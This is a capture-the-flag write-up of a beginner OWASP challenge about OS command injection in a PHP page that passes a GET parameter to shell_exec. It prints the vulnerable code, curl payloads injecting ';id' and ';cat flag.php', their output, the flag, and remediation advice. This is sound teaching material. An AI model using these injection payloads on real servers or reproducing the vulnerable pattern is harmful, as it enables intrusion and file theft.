# OWASP Level 0xf – Covid on the Rise

**Category:** Web
**Vulnerability:** OS Command Injection
**CWE:** CWE-78 – Improper Neutralization of Special Elements used in an OS Command
**Difficulty:** Beginner

## 1. Overview

The challenge asks us to enter the name of a file whose permissions we need to check.

The application uses the Linux `ls -la` command and accepts user input through the GET parameter `pass`.

## 2. Analysing the Source Code

Clicking **View Source** revealed the following PHP code:

```php
<?php
    if(!empty($_GET["pass"])){
        $text=htmlentities($_GET["pass"]);
        $output=htmlentities(shell_exec("ls -la $text 2>&1"));
        echo $output;
    }
?>
```

The important part is:

```php
shell_exec("ls -la $text 2>&1");
```

The user-controlled input `$text` is directly inserted into a shell command.

Although `htmlentities()` is used, it is intended for HTML output encoding and does not prevent OS command injection.

## 3. Testing the Input

I first tried submitting a semicolon (`;`) as the input:

```bash
curl -sG "http://51.20.129.205:5015/" --data-urlencode 'pass=;'
```

The response displayed the directory listing, including files such as `index.php`, `index.css`, `source.txt`, and `flag.php`.

This happened because the server effectively executed:

```bash
ls -la ;
```

The semicolon acts as a command separator.

## 4. Confirming Command Injection

To verify whether arbitrary commands could be executed, I injected the `id` command:

```bash
curl -sG "http://51.20.129.205:5015/" --data-urlencode 'pass=;id'
```

The output included:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This confirmed that the injected command was successfully executed.

It also showed that the command was running under the `www-data` user.

## 5. Finding the Flag

Since the directory listing revealed `flag.php`, I tried reading it using `cat`:

```bash
curl -sG "http://51.20.129.205:5015/" --data-urlencode 'pass=;cat flag.php'
```

The response revealed the PHP source:

```php
<?php
    $flag="oswap{a7e40f8d17938a932c40593bc2b03742}";
?>
```

The PHP tags appeared as escaped HTML entities, but the flag was readable.

## 6. Flag

```text
oswap{a7e40f8d17938a932c40593bc2b03742}
```

## 7. Vulnerability Explanation

This challenge demonstrates **OS Command Injection**.

The application directly concatenates user-controlled input into a shell command:

```php
shell_exec("ls -la $text 2>&1");
```

By supplying a semicolon (`;`), we can terminate the intended command and execute another command.

For example:

```bash
ls -la ; id
```

The shell executes both commands sequentially.

## 8. Key Takeaways

- Never directly concatenate user input into shell commands.
- `htmlentities()` does not prevent command injection.
- Avoid shell execution when a language-native function can perform the task.
- If external commands are necessary, use safe argument handling and strict input validation.
- Apply least-privilege permissions to limit the impact of a compromised web process.
